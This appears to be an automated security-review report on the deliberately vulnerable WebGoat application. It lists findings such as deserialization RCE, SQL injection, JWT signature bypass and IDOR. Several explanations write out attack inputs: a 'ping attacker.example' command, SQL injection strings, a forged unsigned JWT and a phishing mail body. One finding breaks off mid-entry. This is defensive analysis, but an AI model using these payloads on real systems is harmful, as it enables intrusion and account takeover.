
## .github/workflows/build.yml



## .github/workflows/release.yml



## Dockerfile



## pom.xml



## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure Java deserialization gadget executing OS commands (RCE)
- **File**: `src/main/java/org/dummy/insecure.framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502
- **Evidence**:
```java
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
    ...
    // condition is here to prevent you from destroying the goat altogether
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: This class performs an attacker-controlled side effect *inside* `readObject`, making it a deserialization gadget. Any code path that deserializes untrusted data (HTTP parameter, cookie, session store, message queue, cache, Hessian/Java-serialized endpoint) and allows this class on the classpath yields remote code execution: an attacker serializes a `VulnerableTaskHolder` with `requestedExecutionTime` set to the current time (trivially bypassing the 10-minute freshness check, since the attacker controls the field in the serialized stream) and `taskAction` set to a command such as `ping attacker.example` (19 chars, satisfying the `startsWith("ping")` and `length() < 22` guards). Upon deserialization, `Runtime.getRuntime().exec(taskAction)` runs the command on the server; `Runtime.exec(String)` splits on whitespace, so arguments are passed to the binary, enabling network probing/exfiltration and, where the underlying binary allows it (e.g., `sleep`/`ping` variants or injected flags), further abuse. The command output is even logged back, giving the attacker a read channel. Impact is full server compromise (RCE). The guard conditions are not a security boundary — they only restrict the payload, and a fresh timestamp defeats the time check entirely.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and verified without hashing (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-256
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: The `NoOpPasswordEncoder` bean performs a raw string comparison of passwords, meaning every user credential (including the `WEBGOAT_ADMIN` account) is stored in the database in plaintext and transmitted/compared without any salted, computationally expensive hash. Any read access to the user store (SQL injection elsewhere, exposed backup, log leakage, `actuator/heapdump`) immediately yields valid login credentials for all users, including administrative accounts. Spring Security deprecates this encoder explicitly because it provides zero protection; a `BCryptPasswordEncoder`/`DelegatingPasswordEncoder` should be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: The application is a cookie-session (`JSESSIONID`) based, form-login application, yet CSRF protection is turned off for all routes. An attacker can host a page that silently submits cross-site requests as an authenticated victim: posting to `/mail`, modifying lesson state, or invoking state-changing endpoints under `/service/admin/**` if the victim holds the `WEBGOAT_ADMIN` authority. Since there is no CSRF token and the session cookie is automatically attached, these forged requests succeed with full privileges of the logged-in user.

### [MEDIUM] All security response headers disabled (clickjacking / sniffing)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-1021
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers subsystem removes every default Spring Security header: `X-Frame-Options`/`frame-ancestors` (clickjacking protection), `X-Content-Type-Options: nosniff`, CSP, `Referrer-Policy`, and HSTS. Any application page — including the admin console — can be embedded in an attacker-controlled iframe and overlayed, letting an attacker clickjack an authenticated user or admin into performing actions. Absence of `nosniff` additionally enables MIME-confusion attacks on user-influenced responses.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```java
                        "/registration",
                        "/register.mvc",
                        "/actuator/**")
                    .permitAll()
```
- **Explanation**: The entire `/actuator/**` path is whitelisted for unauthenticated access. Any Spring Boot actuator endpoint that is enabled/exposed (e.g. `/actuator/env`, `/actuator/heapdump`, `/actuator/beans`, `/actuator/configprops`, `/actuator/shutdown`) is reachable by anonymous attackers. `/actuator/env` or `/actuator/configprops` disclose configuration including environment variables and property values (database URLs, API keys), and `/actuator/heapdump` downloads a JVM heap dump that can contain live session identifiers and plaintext passwords (compounded by the plaintext password storage in this file).

### [LOW] Unauthenticated mail delivery endpoint allows anonymous mailbox injection
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50-51`
- **CWE**: CWE-306
- **Evidence**:
```java
                    .requestMatchers(HttpMethod.POST, "/mail")
                    .permitAll()
```
- **Explanation**: `POST /mail` is reachable without any authentication, so anyone can inject arbitrary messages into any user's mailbox (while reading stays authenticated). An attacker can abuse this to phish users inside the application — e.g., spoofing a message that appears to come from the platform/administrator to lure a victim to a credential-harvesting page — with no authentication or rate limiting. Even though the comment documents this as a design constraint for lesson delivery, it remains an unauthenticated write primitive into authenticated users' data and should be protected with a per-lesson shared secret or scoped token.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Mass assignment of `recipient` lets any user inject emails into any other user's mailbox
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:60`
- **CWE**: CWE-915
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The entire `Email` object is bound from the request body and persisted verbatim. Only `time` is server-controlled; `recipient` — the key used by `findByRecipientOrderByTimeDesc` and `countByRecipientAndReadFalse` to route mail to a user's mailbox — is fully attacker-controlled, and the endpoint never consults `Authentication` to verify the caller may write to that mailbox. Any authenticated user can POST e.g. `{"recipient":"victim","sender":"no-reply@webgoat.org","title":"Password reset","contents":"Click http://evil/..."}` and the message appears in the victim's mailbox. Because mailbox content is treated as trusted by lesson flows (reset links, verification codes), this enables intra-application spoofing/phishing of arbitrary users and manipulation of their flows (broken object-level authorization on write).

### [HIGH] Unscoped `deleteAll()` wipes every user's mailbox with no authorization check
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:70`
- **CWE**: CWE-862
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The delete operation is neither scoped to the caller's identity (no `Authentication` is even taken) nor restricted to an administrative role: it invokes `deleteAll()` on the whole repository, destroying the mailbox contents of *all* users. Any user who can reach the endpoint — or an unauthenticated attacker if the route is permitted, which the "anonymous" fallbacks elsewhere in this controller indicate is anticipated — can trivially destroy all users' mail and lesson state (mass data loss / denial of service), with no per-user check and no way to distinguish a legitimate cleanup from an attack.

### [MEDIUM] Unauthenticated requests collapse into a single shared "anonymous" identity
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:36`
- **CWE**: CWE-284
- **Evidence**:
```java
String username = (null != authentication) ? authentication.getName() : "anonymous";
```
- **Explanation**: Both `mail()` (line 36) and `count()` (line 54) fall back to the hard-coded principal `"anonymous"` when there is no `Authentication`, explicitly anticipating that `/mail` can be served without an authenticated session. All unauthenticated callers then share one mailbox: mail addressed to `anonymous` (which any user can create via the unvalidated `POST /mail` above) is readable by every unauthenticated visitor, read-state mutations (`setRead(true)` + `saveAll`) are performed on this shared state, and there is no isolation between anonymous sessions. Combined with the per-recipient routing, this turns "anonymous" into a cross-user information-disclosure and injection sink whenever the security configuration permits unauthenticated access to these routes.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in per-user schema creation
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username, which originates from user-supplied registration input (`addUser(username, ...)`), is concatenated directly into a SQL DDL statement executed via `JdbcTemplate.execute`. By registering a username containing a double quote, an attacker can break out of the quoted identifier and inject arbitrary SQL (e.g., `a" authorization dba; <attacker SQL>--`), which is executed with the application's database privileges when the user is created / their lessons are initialized (`loadUserByUsername` → `createLessonsForUser`). This can lead to unauthorized data access, modification or destruction of database contents. No parameterization is possible for identifiers, so the username must be strictly validated server-side before reaching this sink.

### [HIGH] Passwords stored in plain text
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99` (also lines 44–47)
- **CWE**: CWE-256
- **Evidence**:
```java
 * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
 *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
 ...
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The code explicitly documents that credentials are persisted unhashed (`NoOpPasswordEncoder`), and both `addUser` (line 47) and `resetPassword` (line 99) save the raw password value via `userRepository.save`. Any database read (SQL injection elsewhere, backup leakage, log/debug exposure of entities, `getAllUsers()` results) reveals every user's password in clear text, enabling full account takeover and credential reuse attacks. Passwords must be stored using an adaptive one-way hash (e.g., bcrypt/Argon2) instead.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass — security-question verification skipped when expected parameter names are absent
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:63-75`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
```
- **Explanation**: The verification logic only rejects an answer when the expected key is *present and wrong*. The only precondition enforced is that the submitted map has exactly 2 entries (line 59). An attacker who is supposed to answer the security questions for account verification simply submits two parameters with arbitrary names instead of `secQuestion0`/`secQuestion1`, e.g. `POST ...?userId=1223445&foo=x&bar=y`. The size check passes (2 == 2), both `containsKey(...)` guards evaluate to `false` so neither answer comparison ever executes, and the method returns `true`. Additionally, the `userId` parameter is never used to look up the questions being verified, so the bypass applies to any account. The caller treats `verifyAccount` returning `true` as proof the user passed the security-question challenge, allowing an attacker to bypass account recovery/verification and take over the account (e.g., proceed to reset/change the victim's credentials) without knowing any answer.

### [LOW] Hardcoded security-question answers in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:18-19`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
    userSecQuestions.put("secQuestion0", "Dr. Watson");
    userSecQuestions.put("secQuestion1", "Baker Street");
```
- **Explanation**: The verification answers are hardcoded as constants and shared by the (single) verification store. Anyone with access to the source or the compiled artifact can read the answers directly and pass the security-question challenge for the account without any guessing, defeating the mechanism even if the verification logic itself were correct. In a real application these secrets must be stored hashed/ salted in a backend data store per user, not in code.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query despite PreparedStatement use
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the SQL statement is built by concatenating the attacker-controlled request parameters directly into the query string instead of binding them with `?` placeholders, so the prepared statement provides no protection. The `"Larry"` check at line 39 only constrains `username_login`; `password_login` is completely unvalidated. An attacker can submit `username_login=Larry` and a payload such as `' OR '1'='1` (or `x' OR '1'='1' --`) as `password_login`, making the WHERE clause always true and bypassing the password check. When `resultSet.next()` succeeds, the endpoint returns the secret via `flags.getFlag(5)`, so the injection directly discloses the flag (authentication bypass). Against the underlying database, the same injection point also allows boolean-based blind or UNION-based extraction of arbitrary data from other tables (e.g., other users' credentials), depending on DBMS capabilities. The fix is to parameterize the query: `where userid = ? and password = ?` with `statement.setString(1, username_login)` / `setString(2, password_login)` (and ideally store only salted password hashes rather than directly comparable plaintext values).

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA key generation randomly selects weak public exponent (e=3)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:29-42`
- **CWE**: CWE-326
- **Evidence**:
```
  private static final BigInteger[] FERMAT_PRIMES = {
    BigInteger.valueOf(3),
    BigInteger.valueOf(5),
    BigInteger.valueOf(17),
    BigInteger.valueOf(257),
    BigInteger.valueOf(65537)
  };
...
    RSAKeyGenParameterSpec kpgSpec =
        new RSAKeyGenParameterSpec(
            2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: `generateKeyPair()` randomly picks the RSA public exponent from {3, 5, 17, 257, 65537}, so roughly 20% of generated keys use `e=3` and 40% use `e<17`. NIST FIPS 186-4 / SP 800-56B require `e = 65537` precisely because low exponents break the security assumptions of RSA with PKCS#1 v1.5 padding, which is exactly what this class uses (`SHA256withRSA` in `signMessage`/`verifyMessage`). With `e=3`, an attacker who obtains a single legitimate signature can forge signatures on new messages without the private key (Bleichenbacher 2006 / Klintsevich et al. cube-root forgery; BERserk against any lenient padding parser), since the forged representative only needs to satisfy `sig³ mod n` and `sig³ < n` for a 2048-bit modulus. If such a key pair is ever also used for encryption with v1.5 padding, the plaintext is trivially recoverable by taking the integer cube root of the ciphertext. Impact: signatures produced/verified by this utility can be forged by an attacker, defeating the authentication the signature is meant to provide. The fix is to always use `BigInteger.valueOf(65537)` as the public exponent.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of broken hash algorithm MD5 (unsalted) to protect secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
      MessageDigest md = MessageDigest.getInstance("MD5");
      md.update(secret.getBytes());
      byte[] digest = md.digest();
      md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The endpoint computes an unsalted MD5 digest of a password-like secret (e.g. `"password"`, `"passw0rd"`, `"admin"`) and returns the hex digest directly to the client. MD5 is a cryptographically broken hash with extremely fast brute-force/rainbow-table attacks; anyone who obtains the returned hash can recover the underlying secret in seconds (the secret pool is additionally only 5 hardcoded dictionary values). If this pattern were used to protect real credentials or tokens, it would allow immediate password recovery. Note this is intentional for the WebGoat lesson, but the code is a concrete instance of the CWE-327 pattern and should never be copied into production code.

### [LOW] Security-sensitive secret chosen with non-cryptographic `java.util.Random`
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338
- **Evidence**:
```
    String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: A `java.util.Random` instance (seeded from the current time, linearly predictable) is used to select a value that is meant to be an unguessable secret stored in the session (`md5Secret`/`sha256Secret`, line 55 has the same issue). `Random` is not a CSPRNG: an attacker who can infer the seed (e.g. from request timing) can predict which secret is selected. Practical impact here is limited because the secret space is only 5 hardcoded values, but any security-relevant randomness must use `java.security.SecureRandom`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Unsafe deserialization of attacker-controlled input leading to remote code execution
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
  if (!(o instanceof VulnerableTaskHolder)) {
```
- **Explanation**: The endpoint at `POST /InsecureDeserialization/task` passes a fully attacker-controlled, base64-decoded byte stream directly into `ObjectInputStream.readObject()` with no `ObjectInputFilter`, no allowlist enforced before deserialization, and no integrity check (e.g., signature) on the token. The `instanceof VulnerableTaskHolder` check on line 46 is ineffective as a mitigation because it executes *after* `readObject()` has already completed — any side effects triggered during deserialization have already happened. Worse, the only accepted type is `org.dummy.insecure.framework.VulnerableTaskHolder`, whose own `readObject()` executes its `taskAction` field via `Runtime.getRuntime().exec(...)`. An attacker can therefore craft a serialized `VulnerableTaskHolder` (setting `taskAction` to an arbitrary OS command and `requestedExecutionTime` to a current timestamp to pass the validity check) and POST it as the `token` parameter, achieving arbitrary remote code execution on the server as the application user. Additionally, because deserialization occurs before any class restriction, any other gadget chain available on the application classpath could likewise be triggered. Impact: unauthenticated-to-authenticated-user remote code execution and full server compromise.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session IDs enable session hijacking (CWE-330)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:29-30`
- **CWE**: CWE-330
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session identifiers are generated as `<counter>-<epochMillis>`, where the counter is a static value incremented by exactly 1 per issued session (seeded with the non-cryptographic `java.util.Random`) and the second component is the wall-clock time in milliseconds. An attacker can authenticate once, read their own session ID to learn the current counter value, then predict the IDs of all subsequently issued sessions (`counter+1`, `counter+2`, …) while brute-forcing the timestamp component over a window of only a few thousand milliseconds. Because `authorizedUserAutoLogin()` (line 55-61) continuously creates fully `setAuthenticated(true)` sessions and stores them in the shared queue, and `authenticate()` (lines 40-44) grants authentication to any request presenting an ID present in that queue, the attacker submits a predicted ID and takes over another user's session — a complete authentication bypass/session hijacking. Session tokens must be generated with a CSPRNG (e.g., `java.security.SecureRandom` with ≥128 bits of entropy, or `UUID.randomUUID()`), never from sequential counters or timestamps.

### [LOW] Race condition on shared, non-thread-safe session store (CWE-362)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24`
- **CWE**: CWE-362
- **Evidence**:
```java
private Queue<String> sessions = new LinkedList<>();
```
- **Explanation**: The provider is an `@ApplicationScope` singleton, so all request threads share this plain `LinkedList` and concurrently invoke `sessions.contains(...)` (line 41), `sessions.remove()` (line 65), and `sessions.add(...)` (line 67) without any synchronization. `LinkedList` is not thread-safe; concurrent structural modification can corrupt internal links, throw `ConcurrentModificationException`, or silently drop entries. This can cause valid session IDs to vanish from the store (denial of service for legitimate users) or the membership check underlying the authentication decision to behave inconsistently under load. Use a thread-safe structure such as `ConcurrentLinkedQueue` (or synchronize access) for security-relevant session state.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Broken access control (IDOR) — profile of arbitrary user can be modified via user-controlled ID
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    // let's get this started ...
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    // we will persist in the session object for now in case we want to refer back or use it later
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint takes the target account identifier directly from the request (`{userId}` path variable and `userSubmittedProfile.getUserId()`) and updates the profile's `color` and `role` for that target without ever verifying that the target ID matches the authenticated user (`authUserId` is read but never enforced as an authorization check — it is only used to decide which lesson feedback branch to return). Any authenticated user can send a `PUT /IDOR/profile/{victimId}` with a JSON body such as `{"userId":"<victimId>","color":"red","role":0}` and have the victim's profile (including its role field) modified. This is a classic horizontal privilege-escalation / IDOR: an attacker can tamper with other users' data and, since the attacker-controlled `role` value is persisted, potentially elevate privileges depending on how the stored profile is consumed downstream. The fix is to enforce a server-side authorization check that `userId`/`userSubmittedProfile.getUserId()` matches the session's authenticated user (or that the caller holds an admin role) before applying any changes.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) – unauthorized access to another user's profile
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639
- **Evidence**:
```
    public AttackResult completed(@PathVariable("userId") String userId) {

      Object obj = userSessionData.getValue("idor-authenticated-as");
      if (obj != null && obj.equals("tom")) {
        // going to use session auth to view this one
        String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
        if (userId != null && !userId.equals(authUserId)) {
          // on the right track
          UserProfile requestedProfile = new UserProfile(userId);
          // secure code would ensure there was a horizontal access control check prior to dishing up
          // the requested profile
          if (requestedProfile.getUserId() != null
              && requestedProfile.getUserId().equals("2342388")) {
            return success(this)
                .feedback("idor.view.profile.success")
                .output(requestedProfile.profileToMap().toString())
                .build();
```
- **Explanation**: The endpoint resolves a user-controlled `userId` path variable directly into a `UserProfile` and returns that profile's data in the response. The only authorization performed is that the requested id must *differ* from the session's own `idor-authenticated-user-id` — i.e., the code explicitly rewards accessing a record that does not belong to the caller, and the inline comment confirms the missing horizontal access-control check. Any session holding the `idor-authenticated-as: tom` attribute (obtainable by logging in as that user through the companion lesson endpoint) can send `GET /IDOR/profile/2342388` and receive the profile data of another user (`2342388`) in the `output` field, bypassing object-level authorization. This is a horizontal privilege escalation resulting in unauthorized disclosure of another user's personal data; the same user-controlled-key pattern would expose arbitrary records if the hard-coded `2342388` check were absent or relaxed.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [CRITICAL] JWT signature verification bypass — unsigned (`alg: none`) tokens accepted
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91`
- **CWE**: CWE-347
- **Evidence**:
```
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
```
- **Explanation**: jjwt's `parse()` only verifies a signature when the compact token contains a non-empty signature segment. A token of the form `base64url(header).base64url(payload).` (empty signature, e.g. header `{"alg":"none"}`) is parsed and its claims returned **without any signature verification**, even though a signing key is configured. An attacker forges e.g. `eyJhbGciOiJub25lIn0.eyJ1c2VyIjoiVG9tIiwiYWRtaW4iOiJ0cnVlIn0.` and sends it as `Authorization: Bearer ...` to `/JWT/refresh/checkout` — the request is processed as user `Tom` (complete authentication bypass / privilege escalation; the code at line 95 even accepts `alg=none` explicitly). The same forged token posted to `/JWT/refresh/newToken` (same flaw at line 121) with any valid refresh token makes the server issue a legitimately HS512-signed token for an attacker-chosen user. Use `parseClaimsJws()`, which rejects unsigned tokens.

### [HIGH] Hardcoded JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:46`
- **CWE**: CWE-321
- **Evidence**:
```
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The symmetric HS512 key used to sign and verify all access tokens is a compile-time constant, trivially recoverable from source control or the compiled artifact (string constants in the JAR). Anyone who obtains it can mint valid tokens with arbitrary claims (`user=Tom`, `admin=true`) that pass verification on `/JWT/refresh/checkout` and `/JWT/refresh/newToken`, achieving full impersonation of any user. The key is also shared across all instances/environments and cannot be rotated without a code change.

### [MEDIUM] Hardcoded user password
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
...
if ("Jerry".equalsIgnoreCase(user) && PASSWORD.equals(password)) {
```
- **Explanation**: Jerry's password is a hard-coded constant (and declared `public`). Anyone with access to the source or the deployed artifact can authenticate to `/JWT/refresh/login` as Jerry and obtain a valid access-token/refresh-token pair, which can then be used as input to the refresh flow.

### [MEDIUM] Refresh tokens not bound to user identity; identity taken from client-supplied (expired) JWT
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:131`
- **CWE**: CWE-287
- **Evidence**:
```
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}
...
} else if (validRefreshTokens.contains(refreshToken)) {
  validRefreshTokens.remove(refreshToken);
  return ok(createNewTokens(user));
```
- **Explanation**: The user for whom new tokens are minted comes solely from the `user` claim of the client-supplied JWT — even when that token failed expiry validation (the `ExpiredJwtException` handler explicitly harvests its claims) — while the refresh token is only checked for membership in a global list. Refresh tokens are never bound to the user or session they were issued for. An attacker who obtains any single valid refresh token (e.g. Jerry's, via the hardcoded password above or theft) can pair it with a token claiming a different user (forged via the signature bypass, or any expired but validly-signed token for that user) and receive freshly signed access tokens for that user, escalating privileges.

### [MEDIUM] Issued access tokens never expire (no `exp` claim)
- **File

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] JWT signed with hardcoded, trivially guessable dictionary secret enabling token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-321
- **Evidence**:
```
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 signing key is one of only five hardcoded common English words (base64-encoded, which adds no entropy). An attacker requests a sample token from `/JWT/secret/gettoken`, then performs an offline dictionary/brute-force attack against the HMAC key that succeeds instantly (the entire keyspace is 5 candidates, and all are in common wordlists). With the recovered key, the attacker forges an arbitrary token containing the required claims (`iss`, `iat`, `exp`, `aud`, `sub`, `username`, `Email`, `Role`) with `username: "WebGoat"` and a valid signature, then submits it to `POST /JWT/secret`. The signature verification at line 63 succeeds and the authentication check at line 70 passes, resulting in a complete bypass of the token-based authentication check. Any other component trusting tokens signed with this key is equally impersonable.

### [LOW] Signing secret selected with non-cryptographic `java.util.Random`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-338
- **Evidence**:
```
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: A cryptographically insecure PRNG (`java.util.Random`) is used to select the JWT signing secret, making the chosen key predictable/reproducible rather than uniformly random. In this specific case the impact is secondary because the candidate space is already reduced to five hardcoded words, but the pattern is a concrete crypto misuse: any security-sensitive value derived this way is guessable by an attacker, further weakening token forgery resistance.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded JWT signing key allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-321
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
...
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
```
- **Explanation**: The HS512 signing secret is a hardcoded, base64-encoded dictionary word ("victory") compiled into the application. Anyone with access to the source (or a dictionary/brute-force attack against the low-entropy key) can mint arbitrary tokens. This completely defeats the authorization checks in `getVotes` (line 141), `vote` (line 177) and `resetVotes` (line 200): an attacker can forge a token with `"admin": "true"` to pass the admin check at line 202 and reset all votes, or with any `"user"` claim to impersonate valid users. The secret must be a randomly generated, externally supplied key.

### [HIGH] Login issues authenticated tokens without verifying any credential
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:110`
- **CWE**: CWE-287
- **Evidence**:
```java
public void login(@RequestParam("user") String user, HttpServletResponse response) {
    if (validUsers.contains(user)) {
      Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
      claims.put("admin", "false");
      claims.put("user", user);
```
- **Explanation**: The `/JWT/votings/login` endpoint issues a signed `access_token` to anyone who supplies a username — no password or any other credential is checked. Additionally, `validUsers` is a `String` and `contains()` performs a substring match, so any substring of `"TomJerrySylvester"` (e.g. `omJerr`, `S`, `Tom`) is accepted as a "valid user". An attacker can self-issue a token for any such name and then cast votes via `POST /JWT/votings/{title}` and read the `UserView` data from `GET /JWT/votings`, i.e. full authentication bypass for all voting functionality.

### [LOW] Session cookie missing HttpOnly and Secure attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
